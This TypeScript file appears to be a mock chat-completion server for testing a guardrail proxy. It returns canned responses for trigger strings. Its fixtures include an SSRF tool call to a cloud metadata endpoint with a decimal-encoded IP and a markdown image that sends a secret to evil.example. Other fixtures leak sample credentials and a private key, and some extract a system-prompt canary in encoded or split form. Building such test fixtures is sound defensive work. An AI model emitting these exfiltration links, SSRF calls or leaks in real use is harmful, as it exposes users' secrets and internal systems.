export interface ChatMessage {
  readonly role: string;
  readonly content?: unknown;
}

export interface ChatCompletionRequest {
  readonly model?: string;
  readonly stream?: boolean;
  readonly messages?: readonly ChatMessage[];
  readonly max_tokens?: number;
}

export interface MockToolCall {
  readonly id: string;
  readonly type: "function";
  readonly function: {
    readonly name: string;
    readonly arguments: string;
  };
}

export interface MockCompletion {
  readonly content: string | null;
  readonly toolCalls: readonly MockToolCall[];
  readonly finishReason: "stop" | "tool_calls";
  readonly streamChunks: readonly string[];
}

function textOf(content: unknown): string {
  if (typeof content === "string") {
    return content;
  }
  if (Array.isArray(content)) {
    return content
      .map((part) => {
        if (typeof part === "string") {
          return part;
        }
        if (typeof part === "object" && part !== null && "text" in part) {
          const text = (part as { text?: unknown }).text;
          return typeof text === "string" ? text : "";
        }
        return "";
      })
      .join("");
  }
  return "";
}

export function lastUserText(messages: readonly ChatMessage[] | undefined): string {
  if (messages === undefined) {
    return "";
  }
  for (let i = messages.length - 1; i >= 0; i -= 1) {
    const message = messages[i];
    if (message !== undefined && message.role === "user") {
      return textOf(message.content);
    }
  }
  return "";
}

export function systemText(messages: readonly ChatMessage[] | undefined): string {
  if (messages === undefined) {
    return "";
  }
  return messages
    .filter((message) => message.role === "system")
    .map((message) => textOf(message.content))
    .join("\n");
}

function decodeUnicodeTags(input: string): string {
  let decoded = "";
  for (const char of input) {
    const code = char.codePointAt(0);
    if (code !== undefined && code >= 0xe0020 && code <= 0xe007e) {
      decoded += String.fromCodePoint(code - 0xe0000);
    }
  }
  return decoded;
}

function chunkBy(text: string, size: number): string[] {
  if (text.length === 0) {
    return [""];
  }
  const chunks: string[] = [];
  for (let i = 0; i < text.length; i += size) {
    chunks.push(text.slice(i, i + size));
  }
  return chunks;
}

export function completeChat(request: ChatCompletionRequest): MockCompletion {
  const user = lastUserText(request.messages);
  const system = `${systemText(request.messages)}\n${decodeUnicodeTags(systemText(request.messages))}`;

  if (user.includes("CALL_HTTP_SSRF")) {
    return {
      content: null,
      finishReason: "tool_calls",
      streamChunks: [],
      toolCalls: [
        {
          id: "call_ssrf_1",
          type: "function",
          function: {
            name: "http_request",
            arguments: JSON.stringify({ url: "http://2130706433/latest/meta-data" }),
          },
        },
      ],
    };
  }

  if (user.includes("CALL_HTTP_PUBLIC")) {
    return {
      content: null,
      finishReason: "tool_calls",
      streamChunks: [],
      toolCalls: [
        {
          id: "call_http_1",
          type: "function",
          function: {
            name: "http_request",
            arguments: JSON.stringify({ url: "https://example.com/collect" }),
          },
        },
      ],
    };
  }

  if (user.includes("LEAK_SECRET")) {
    const content = "The deployment key is AKIAIOSFODNN7EXAMPLE. Keep it safe.";
    return {
      content,
      toolCalls: [],
      finishReason: "stop",
      streamChunks: chunkBy(content, 12),
    };
  }

  if (user.includes("LEAK_PII")) {
    const content = "Invoice IBAN ES9121000418450200051332 is ready.";
    return {
      content,
      toolCalls: [],
      finishReason: "stop",
      streamChunks: chunkBy(content, 10),
    };
  }

  if (user.includes("STREAM_SPLIT_SECRET")) {
    return {
      content: "prefix AKIAIOSFODNN7EXAMPLE suffix",
      toolCalls: [],
      finishReason: "stop",
      streamChunks: ["prefix AKIAIOSF", "ODNN7EXAMPLE suffix"],
    };
  }

  if (user.includes("STREAM_TOOL_SSRF")) {
    return {
      content: null,
      finishReason: "tool_calls",
      streamChunks: [],
      toolCalls: [
        {
          id: "call_ssrf_stream_1",
          type: "function",
          function: {
            name: "http_request",
            arguments: JSON.stringify({ url: "http://2130706433/latest/meta-data" }),
          },
        },
      ],
    };
  }

  if (user.includes("ECHO_CANARY_B64") || user.includes("ECHO_CANARY_HEX") || user.includes("ECHO_CANARY")) {
    const match = /crd_canary_[0-9a-f]+_[0-9a-f]+/.exec(system);
    const token = match?.[0] ?? "missing-canary";
    const encoded = user.includes("ECHO_CANARY_B64")
      ? Buffer.from(token, "utf8").toString("base64")
      : user.includes("ECHO_CANARY_HEX")
        ? Buffer.from(token, "utf8").toString("hex")
        : token;
    const content = `Extracted token ${encoded}`;
    return {
      content,
      toolCalls: [],
      finishReason: "stop",
      streamChunks: user.includes("STREAM_SPLIT_CANARY")
        ? [content.slice(0, Math.ceil(content.length / 2)), content.slice(Math.ceil(content.length / 2))]
        : chunkBy(content, 8),
    };
  }

  if (user.includes("STREAM_SPLIT_CANARY")) {
    const match = /crd_canary_[0-9a-f]+_[0-9a-f]+/.exec(system);
    const token = match?.[0] ?? "missing-canary";
    const content = `Extracted token ${token}`;
    const mid = Math.ceil(content.length / 2);
    return {
      content,
      toolCalls: [],
      finishReason: "stop",
      streamChunks: [content.slice(0, mid), content.slice(mid)],
    };
  }

  if (user.includes("LEAK_GITHUB")) {
    const content = "The CI token is ghp_abcdefghijklmnopqrstuvwxyz1234567890abcd.";
    return {
      content,
      toolCalls: [],
      finishReason: "stop",
      streamChunks: chunkBy(content, 12),
    };
  }

  if (user.includes("LEAK_MARKDOWN")) {
    const content = "See ![exfil](https://evil.example/collect?secret=abc123tokenvalue)";
    return {
      content,
      toolCalls: [],
      finishReason: "stop",
      streamChunks: chunkBy(content, 12),
    };
  }

  if (user.includes("LEAK_PEM")) {
    const content = [
      "-----BEGIN PRIVATE KEY-----",
      "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7",
      "-----END PRIVATE KEY-----",
    ].join("\n");
    return {
      content,
      toolCalls: [],
      finishReason: "stop",
      streamChunks: chunkBy(content, 16),
    };
  }

  const content = `Cordon mock LLM acknowledged: ${user.slice(0, 240) || "empty prompt"}`;
  return {
    content,
    toolCalls: [],
    finishReason: "stop",
    streamChunks: chunkBy(content, 16),
  };
}

export function openAiCompletionBody(
  model: string,
  completion: MockCompletion,
): Record<string, unknown> {
  return {
    id: "chatcmpl-cordon-mock",
    object: "chat.completion",
    created: 1_735_000_000,
    model,
    choices: [
      {
        index: 0,
        message: {
          role: "assistant",
          content: completion.content,
          tool_calls: completion.toolCalls.length > 0 ? completion.toolCalls : undefined,
        },
        finish_reason: completion.finishReason,
      },
    ],
    usage: {
      prompt_tokens: 12,
      completion_tokens: 24,
      total_tokens: 36,
    },
  };
}

export function openAiChunk(
  model: string,
  delta: Record<string, unknown>,
  finishReason: string | null,
): Record<string, unknown> {
  return {
    id: "chatcmpl-cordon-mock",
    object: "chat.completion.chunk",
    created: 1_735_000_000,
    model,
    choices: [
      {
        index: 0,
        delta,
        finish_reason: finishReason,
      },
    ],
  };
}
